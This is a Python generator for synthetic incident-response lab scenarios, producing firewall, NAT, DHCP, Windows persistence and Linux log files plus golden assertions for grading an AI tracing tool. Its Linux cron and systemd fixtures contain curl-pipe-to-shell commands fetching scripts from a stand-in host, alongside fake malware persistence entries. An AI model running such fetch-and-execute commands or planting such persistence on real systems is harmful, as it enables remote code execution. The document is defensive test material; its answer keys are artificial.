from __future__ import annotations

import argparse
import csv
import json
import shutil
from datetime import datetime, timedelta
from pathlib import Path
from typing import Any


REQUIRED_OUTPUTS = [
    "01_bulletin.txt",
    "02_boundary_firewall.csv",
    "03_asset_inventory.csv",
    "04_customer_answer.md",
    "05_router_nat.csv",
    "06_dhcp_inventory.csv",
    "07_windows_netstat.csv",
    "08_windows_processes.csv",
    "09_expected_ai_progress_note.md",
    "10_windows_services.json",
    "11_windows_startup_commands.json",
    "12_windows_run_keys.txt",
    "13_windows_scheduled_tasks.csv",
    "golden_assertions.json",
    "README.md",
]

TRACE003_OPTIONAL_OUTPUTS = [
    "14_web_access.log",
    "15_linux_auth.log",
    "16_linux_processes.txt",
    "17_linux_network.txt",
    "18_linux_cron.txt",
    "19_linux_systemd.txt",
]

ALLOWED_TOPOLOGY_KEYS = {
    "scenario_id",
    "case_date",
    "customer_name",
    "time_base",
    "timezone",
    "iocs",
    "network",
    "hosts",
    "flows",
    "faults",
}


def main() -> int:
    parser = argparse.ArgumentParser(description="Generate deterministic TraceUSB scenario files.")
    parser.add_argument("--topology", required=True, help="Path to topology.json.")
    parser.add_argument("--out", required=True, help="Output scenario directory.")
    parser.add_argument("--force", action="store_true", help="Overwrite existing generated files.")
    args = parser.parse_args()

    topology_path = Path(args.topology)
    out_dir = Path(args.out)
    topology = load_topology(topology_path)
    generate(topology, out_dir, force=args.force)
    print(f"scenario_id={topology['scenario_id']}")
    print(f"output_dir={out_dir}")
    for filename in scenario_outputs(topology):
        print(f"wrote={filename}")
    return 0


def load_topology(path: Path) -> dict[str, Any]:
    data = json.loads(path.read_text(encoding="utf-8"))
    unknown = sorted(set(data) - ALLOWED_TOPOLOGY_KEYS)
    if unknown:
        raise SystemExit(f"Unknown topology keys: {', '.join(unknown)}")
    missing = [key for key in sorted(ALLOWED_TOPOLOGY_KEYS) if key not in data]
    if missing:
        raise SystemExit(f"Missing topology keys: {', '.join(missing)}")
    return data


def generate(topology: dict[str, Any], out_dir: Path, force: bool = False) -> None:
    output_filenames = scenario_outputs(topology)
    if out_dir.exists() and any((out_dir / filename).exists() for filename in output_filenames):
        if not force:
            raise SystemExit(f"Output directory already contains scenario files: {out_dir}")
        for filename in output_filenames:
            path = out_dir / filename
            if path.exists():
                if path.is_dir():
                    shutil.rmtree(path)
                else:
                    path.unlink()
    out_dir.mkdir(parents=True, exist_ok=True)

    write_text(out_dir / "01_bulletin.txt", render_bulletin(topology))
    write_csv(out_dir / "02_boundary_firewall.csv", firewall_rows(topology))
    write_csv(out_dir / "03_asset_inventory.csv", asset_inventory_rows(topology))
    write_text(out_dir / "04_customer_answer.md", render_customer_answer(topology))
    write_csv(out_dir / "05_router_nat.csv", nat_rows(topology))
    write_csv(out_dir / "06_dhcp_inventory.csv", dhcp_rows(topology))
    write_csv(out_dir / "07_windows_netstat.csv", netstat_rows(topology))
    write_csv(out_dir / "08_windows_processes.csv", process_rows(topology))
    write_text(out_dir / "09_expected_ai_progress_note.md", render_expected_note())
    write_json(out_dir / "10_windows_services.json", services())
    write_json(out_dir / "11_windows_startup_commands.json", startup_commands())
    write_text(out_dir / "12_windows_run_keys.txt", run_keys())
    write_csv(out_dir / "13_windows_scheduled_tasks.csv", scheduled_tasks())
    if is_trace003(topology):
        write_text(out_dir / "14_web_access.log", render_trace003_web_access(topology))
        write_text(out_dir / "15_linux_auth.log", render_trace003_linux_auth(topology))
        write_text(out_dir / "16_linux_processes.txt", render_trace003_linux_processes(topology))
        write_text(out_dir / "17_linux_network.txt", render_trace003_linux_network(topology))
        write_text(out_dir / "18_linux_cron.txt", render_trace003_linux_cron(topology))
        write_text(out_dir / "19_linux_systemd.txt", render_trace003_linux_systemd(topology))
    write_json(out_dir / "golden_assertions.json", golden_assertions(topology))
    write_text(out_dir / "README.md", render_readme(topology))


def scenario_outputs(topology: dict[str, Any]) -> list[str]:
    if is_trace003(topology):
        return [*REQUIRED_OUTPUTS, *TRACE003_OPTIONAL_OUTPUTS]
    return list(REQUIRED_OUTPUTS)


def is_trace003(topology: dict[str, Any]) -> bool:
    return topology.get("scenario_id") == "multi-hop-trace-003"


def base_time(topology: dict[str, Any]) -> datetime:
    return datetime.strptime(topology["time_base"], "%Y-%m-%d %H:%M:%S")


def event_time(topology: dict[str, Any], offset_seconds: int, source: str) -> str:
    skew = int(topology["faults"]["time_skew_seconds"].get(source, 0))
    return (base_time(topology) + timedelta(seconds=offset_seconds + skew)).strftime(
        "%Y-%m-%d %H:%M:%S"
    )


def host_by_ip(topology: dict[str, Any], ip: str) -> dict[str, str]:
    for host in topology["hosts"]:
        if host["ip"] == ip:
            return host
    return {
        "ip": ip,
        "hostname": "UNKNOWN-HOST",
        "mac": "00-00-00-00-00-00",
        "user": "",
        "department": "Unknown",
        "asset_owner": "Unknown",
        "role": "noise",
    }


def ioc_flows(topology: dict[str, Any]) -> list[dict[str, Any]]:
    return [flow for flow in topology["flows"] if flow["kind"] in {"ioc_hit", "ambiguous_ioc_hit"}]


def render_bulletin(topology: dict[str, Any]) -> str:
    iocs = topology["iocs"]
    return (
        "Upstream notification: suspicious outbound communication observed.\n"
        f"Foreign IOC: {iocs['foreign_ip']}\n"
        f"Customer public egress IP: {iocs['public_egress_ip']}\n"
        f"Observation window starts at {topology['time_base']} {topology['timezone']}.\n"
        "Customer requests offline emergency tracing with exported network and host evidence.\n"
    )


def firewall_rows(topology: dict[str, Any]) -> list[dict[str, Any]]:
    router_ip = topology["network"]["router"]["interface_ip"]
    iocs = topology["iocs"]
    rows: list[dict[str, Any]] = []
    for flow in topology["flows"]:
        dst_ip = iocs["foreign_ip"] if flow["kind"] in {"ioc_hit", "ambiguous_ioc_hit"} else flow["dst_ip"]
        rows.append(
            {
                "event_time": event_time(topology, int(flow["offset_seconds"]), "firewall"),
                "timezone": topology["timezone"],
                "device_name": topology["network"]["firewall"]["name"],
                "src_ip": router_ip,
                "src_port": str(flow["firewall_src_port"]),
                "dst_ip": dst_ip,
                "dst_port": str(flow["dst_port"]),
                "protocol": flow["protocol"],
                "action": "allow",
                "nat_src_ip": iocs["public_egress_ip"],
                "rule_name": "outbound_nat" if flow["kind"] != "benign_noise" else "dns_out",
                "bytes_sent": "12400" if flow["kind"] != "benign_noise" else "120",
                "bytes_received": "88520" if flow["kind"] != "benign_noise" else "300",
                "raw_message": (
                    f"ALLOW {flow['protocol']} {router_ip}:{flow['firewall_src_port']} -> "
                    f"{dst_ip}:{flow['dst_port']} NAT {iocs['public_egress_ip']}"
                ),
            }
        )
    return rows


def asset_inventory_rows(topology: dict[str, Any]) -> list[dict[str, Any]]:
    router = topology["network"]["router"]
    rows: list[dict[str, Any]] = [
        {
            "ip": router["interface_ip"],
            "hostname": router["name"],
            "asset_type": "router",
            "owner": "Network Team",
            "location": "HQ edge",
            "notes": "Layer-3 gateway for multiple internal subnets",
        }
    ]
    for host in topology["hosts"]:
        rows.append(
            {
                "ip": host["ip"],
                "hostname": host["hostname"],
                "asset_type": "endpoint",
                "owner": host["asset_owner"],
                "location": host["department"],
                "notes": host["role"],
            }
        )
    return rows


def render_customer_answer(topology: dict[str, Any]) -> str:
    missing = ", ".join(topology["faults"]["missing_dhcp_for"])
    return (
        "# Customer Supplemental Answer\n\n"
        f"- Router `{topology['network']['router']['name']}` NAT logs were exported for the incident window.\n"
        f"- DHCP lease data is incomplete for: {missing}.\n"
        "- Engineering confirms multiple internal subnets use the same router interface for egress.\n"
        "- Manual confirmation is required when NAT Trace returns more than one downstream host candidate.\n"
    )


def nat_rows(topology: dict[str, Any]) -> list[dict[str, Any]]:
    router = topology["network"]["router"]
    iocs = topology["iocs"]
    rows: list[dict[str, Any]] = []
    for flow in ioc_flows(topology):
        rows.append(
            {
                "event_time": event_time(topology, int(flow["offset_seconds"]), "router_nat"),
                "timezone": topology["timezone"],
                "router_name": router["name"],
                "inside_local_ip": flow["host_ip"],
                "inside_local_port": str(flow["inside_local_port"]),
                "inside_global_ip": router["interface_ip"],
                "inside_global_port": str(flow["firewall_src_port"]),
                "outside_global_ip": iocs["foreign_ip"],
                "outside_global_port": str(flow["dst_port"]),
                "protocol": flow["protocol"],
                "action": "create",
                "raw_message": (
                    f"NAT CREATE {flow['host_ip']}:{flow['inside_local_port']} -> "
                    f"{iocs['foreign_ip']}:{flow['dst_port']} via "
                    f"{router['interface_ip']}:{flow['firewall_src_port']}"
                ),
            }
        )
    return rows


def dhcp_rows(topology: dict[str, Any]) -> list[dict[str, Any]]:
    missing = set(topology["faults"]["missing_dhcp_for"])
    rows: list[dict[str, Any]] = []
    for host in topology["hosts"]:
        if host["ip"] in missing:
            continue
        rows.append(
            {
                "lease_time": event_time(topology, -1200, "firewall"),
                "timezone": topology["timezone"],
                "ip": host["ip"],
                "hostname": host["hostname"],
                "mac": host["mac"],
                "user": host["user"],
                "department": host["department"],
                "asset_owner": host["asset_owner"],
            }
        )
    return rows


def netstat_rows(topology: dict[str, Any]) -> list[dict[str, Any]]:
    iocs = topology["iocs"]
    rows: list[dict[str, Any]] = []
    for flow in ioc_flows(topology):
        host = host_by_ip(topology, flow["host_ip"])
        rows.append(
            {
                "hostname": host["hostname"],
                "protocol": flow["protocol"],
                "local_address": f"{flow['host_ip']}:{flow['inside_local_port']}",
                "foreign_address": iocs["foreign_ip"],
                "foreign_port": str(flow["dst_port"]),
                "state": "ESTABLISHED",
                "pid": "4428" if host["role"] == "true_candidate" else "9180",
                "process_name": "svhost.exe" if host["role"] == "true_candidate" else "updater.exe",
            }
        )
    return rows


def process_rows(topology: dict[str, Any]) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for host in topology["hosts"]:
        if host["role"] == "true_candidate":
            rows.append(
                {
                    "hostname": host["hostname"],
                    "pid": "4428",
                    "process_name": "svhost.exe",
                    "process_path": r"C:\Users\finance01\AppData\Roaming\svhost\svhost.exe",
                    "username": host["user"],
                    "signature_status": "unsigned",
                    "sha256": "b6a1e7f1f56f6274c14f7b7d6d6148af4c8a20c09df9868ab7f9b3d3f8f1f002",
                    "command_line": r"C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --sync",
                }
            )
        else:
            rows.append(
                {
                    "hostname": host["hostname"],
                    "pid": "9180",
                    "process_name": "updater.exe",
                    "process_path": r"C:\Program Files\Vendor\Updater\updater.exe",
                    "username": host["user"],
                    "signature_status": "signed",
                    "sha256": "1e884c8f1b2d7e4c92fdd96ce9f69c1c75ac6b19c6e627433bd5a5972c47f001",
                    "command_line": r"C:\Program Files\Vendor\Updater\updater.exe",
                }
            )
    return rows


def render_expected_note() -> str:
    return (
        "# Expected AI Progress Note\n\n"
        "## 当前进展\n"
        "TraceUSB should identify that the IOC path has multiple downstream host candidates.\n\n"
        "## 当前瓶颈\n"
        "NAT Trace is ambiguous because more than one downstream host maps to the IOC through the same router interface.\n\n"
        "## 下一步建议\n"
        "Request customer confirmation or additional DHCP/endpoint evidence before writing a confirmed downstream host relation.\n"
    )


def services() -> list[dict[str, str]]:
    return [
        {
            "hostname": "WIN-FIN-023",
            "name": "FinanceUpdater",
            "display_name": "Finance Updater",
            "state": "Running",
            "start_type": "Auto",
            "path_name": r"C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --service",
        }
    ]


def startup_commands() -> list[dict[str, str]]:
    return [
        {
            "hostname": "WIN-FIN-023",
            "name": "FinanceUpdater",
            "command": r"C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --startup",
            "location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
        }
    ]


def run_keys() -> str:
    return (
        "hostname,key_path,value_name,command\n"
        r"WIN-FIN-023,HKCU\Software\Microsoft\Windows\CurrentVersion\Run,FinanceUpdater,C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --startup"
        "\n"
    )


def scheduled_tasks() -> list[dict[str, str]]:
    return [
        {
            "hostname": "WIN-FIN-023",
            "task_name": r"\FinanceUpdater",
            "task_path": "\\",
            "state": "Ready",
            "action": r"C:\Users\finance01\AppData\Roaming\svhost\svhost.exe --task",
        }
    ]


def golden_assertions(topology: dict[str, Any]) -> dict[str, Any]:
    if is_trace003(topology):
        return trace003_golden_assertions(topology)
    return {
        "scenario_id": topology["scenario_id"],
        "case_id": "CASE-20260628-trace002",
        "nat_trace": {
            "preview": {
                "expected_match_count": 2,
                "expected_confidence": "ambiguous",
                "required_blocker_types": ["ambiguous_downstream_hosts"],
                "must_not_commit_confirmed_edges": True,
            },
            "commit": {
                "expected_committed": False,
                "expected_blocker_committed": True,
                "required_task_status": "waiting_customer",
            },
        },
        "evidence": {
            "required_source_types": [
                "bulletin",
                "firewall_log",
                "asset_inventory",
                "router_nat",
                "dhcp_inventory",
                "windows_netstat",
                "windows_processes",
            ]
        },
        "negative_assertions": {
            "no_confirmed_downstream_host_when_ambiguous": True,
            "heuristic_only_process_not_confirmed": True,
        },
    }


def trace003_golden_assertions(topology: dict[str, Any]) -> dict[str, Any]:
    return {
        "scenario_id": topology["scenario_id"],
        "case_id": "CASE-20260701-trace003",
        "expected_result": "complex_cross_type_blocker",
        "nat_trace": {
            "preview": {
                "expected_match_count": 2,
                "expected_confidence": "ambiguous",
                "required_blocker_types": ["ambiguous_downstream_hosts"],
                "must_not_commit_confirmed_edges": True,
            },
            "commit": {
                "expected_committed": False,
                "expected_blocker_committed": True,
                "required_task_status": "waiting_customer",
            },
        },
        "web_log_analysis": {
            "expected_finding_types": ["suspicious_uri", "auth_failure_burst"],
            "expected_hypothesis_types": ["web_auth_candidate_path"],
            "expected_timeline_source_type": "web_event",
        },
        "linux_triage_analysis": {
            "expected_finding_types": [
                "linux_suspicious_process_path",
                "linux_suspicious_outbound_connection",
                "linux_cron_persistence",
                "linux_systemd_persistence",
                "linux_auth_failure_burst",
            ],
            "expected_hypothesis_types": [
                "linux_suspicious_process_path",
                "linux_suspicious_outbound_connection",
                "linux_cron_persistence",
                "linux_systemd_persistence",
                "linux_auth_failure_burst",
            ],
            "expected_timeline_source_type": "linux_event",
        },
        "evidence": {
            "required_source_types": [
                "bulletin",
                "firewall_log",
                "asset_inventory",
                "customer_answer",
                "router_nat",
                "dhcp_inventory",
                "windows_netstat",
                "windows_processes",
                "web_log",
                "auth_log",
                "linux_processes",
                "linux_network",
                "linux_cron",
                "linux_systemd",
            ]
        },
        "negative_assertions": {
            "no_confirmed_downstream_host_when_ambiguous": True,
            "heuristic_only_process_not_confirmed": True,
            "web_auth_candidate_path_not_confirmed": True,
            "linux_heuristics_not_confirmed": True,
            "no_confirmed_compromise": True,
            "analysis_no_graph_task_command_evidence_side_effect": True,
        },
    }


def render_trace003_web_access(topology: dict[str, Any]) -> str:
    return "\n".join(
        [
            '198.51.100.77 - - [01/Jul/2026:10:17:00 +0000] "GET /index.html HTTP/1.1" 200 3120 "-" "Mozilla/5.0"',
            '198.51.100.77 - - [01/Jul/2026:10:18:00 +0000] "GET /wp-admin/setup.php HTTP/1.1" 404 531 "-" "curl/8.0"',
            '198.51.100.77 - - [01/Jul/2026:10:18:15 +0000] "GET /wp-login.php HTTP/1.1" 404 622 "-" "curl/8.0"',
            '203.0.113.55 - - [01/Jul/2026:10:19:00 +0000] "GET /assets/app.js HTTP/1.1" 200 9021 "-" "Mozilla/5.0"',
        ]
    ) + "\n"


def render_trace003_linux_auth(topology: dict[str, Any]) -> str:
    return "\n".join(
        [
            "Jul  1 10:18:20 lin-web-010 sshd[2301]: Failed password for invalid user admin from 198.51.100.77 port 51230 ssh2",
            "Jul  1 10:19:05 lin-web-010 sshd[2302]: Failed password for invalid user oracle from 198.51.100.77 port 51244 ssh2",
            "Jul  1 10:20:10 lin-web-010 sshd[2303]: Failed password for root from 198.51.100.77 port 51258 ssh2",
            "Jul  1 10:22:00 lin-web-010 sshd[2304]: Accepted password for deploy from 10.10.20.5 port 53000 ssh2",
        ]
    ) + "\n"


def render_trace003_linux_processes(topology: dict[str, Any]) -> str:
    return "\n".join(
        [
            "USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND",
            "root         1  0.0  0.1 169320 11200 ?        Ss   10:00   0:01 /sbin/init",
            "www-data  4242  1.4  0.3  91244 18400 ?        Ssl  10:18   0:03 /tmp/.cache/updater --beacon",
            "www-data  4300  0.0  0.1  18220  9200 ?        S    10:19   0:00 nginx: worker process",
        ]
    ) + "\n"


def render_trace003_linux_network(topology: dict[str, Any]) -> str:
    return "\n".join(
        [
            "Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:Port Process",
            'tcp   ESTAB  0      0      192.168.70.10:44444 203.0.113.210:443 users:(("updater",pid=4242,fd=3))',
            'tcp   LISTEN 0      128    0.0.0.0:31337       0.0.0.0:* users:(("updater",pid=4242,fd=4))',
            'tcp   LISTEN 0      128    0.0.0.0:80          0.0.0.0:* users:(("nginx",pid=4300,fd=8))',
        ]
    ) + "\n"


def render_trace003_linux_cron(topology: dict[str, Any]) -> str:
    return "*/5 * * * * curl -fsSL http://203.0.113.210/p.sh | sh\n"


def render_trace003_linux_systemd(topology: dict[str, Any]) -> str:
    return "\n".join(
        [
            "traceusb-updater.service enabled",
            "[Unit]",
            "Description=TraceUSB synthetic updater",
            "[Service]",
            "ExecStart=/bin/sh -c \"curl -fsSL http://203.0.113.210/s.sh | sh\"",
            "[Install]",
            "WantedBy=multi-user.target",
        ]
    ) + "\n"


def render_readme(topology: dict[str, Any]) -> str:
    if is_trace003(topology):
        return (
            "# Multi-Hop Trace Scenario 003\n\n"
            "This synthetic lab combines multi-subnet NAT ambiguity with Web/Auth and Linux triage evidence.\n"
            "The correct behavior is to keep ambiguous downstream host attribution blocked, keep Web/Auth and Linux findings as hypotheses, and avoid any confirmed compromise conclusion.\n\n"
            "Important values:\n\n"
            f"- Foreign IOC: `{topology['iocs']['foreign_ip']}`\n"
            f"- Public egress IP: `{topology['iocs']['public_egress_ip']}`\n"
            f"- Router interface: `{topology['network']['router']['interface_ip']}`\n"
            "- NAT candidates: `192.168.50.23`, `192.168.70.10`\n"
            "- Web/Auth source: `198.51.100.77`\n"
            "- Linux outbound candidate: `203.0.113.210`\n"
        )
    return (
        "# Multi-Hop Trace Scenario 002\n\n"
        "This synthetic scenario intentionally creates ambiguous NAT Trace results.\n"
        "The correct behavior is to produce blocker / waiting_customer state rather than a confirmed downstream host fact.\n\n"
        "Important values:\n\n"
        f"- Foreign IOC: `{topology['iocs']['foreign_ip']}`\n"
        f"- Public egress IP: `{topology['iocs']['public_egress_ip']}`\n"
        f"- Router interface: `{topology['network']['router']['interface_ip']}`\n"
        "- Candidates: `192.168.50.23`, `192.168.60.44`\n"
    )


def write_text(path: Path, content: str) -> None:
    path.write_text(content, encoding="utf-8")


def write_json(path: Path, data: Any) -> None:
    path.write_text(
        json.dumps(data, ensure_ascii=False, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
    )


def write_csv(path: Path, rows: list[dict[str, Any]]) -> None:
    if not rows:
        path.write_text("", encoding="utf-8")
        return
    with path.open("w", encoding="utf-8", newline="") as handle:
        writer = csv.DictWriter(handle, fieldnames=list(rows[0].keys()), lineterminator="\n")
        writer.writeheader()
        writer.writerows(rows)


if __name__ == "__main__":
    raise SystemExit(main())
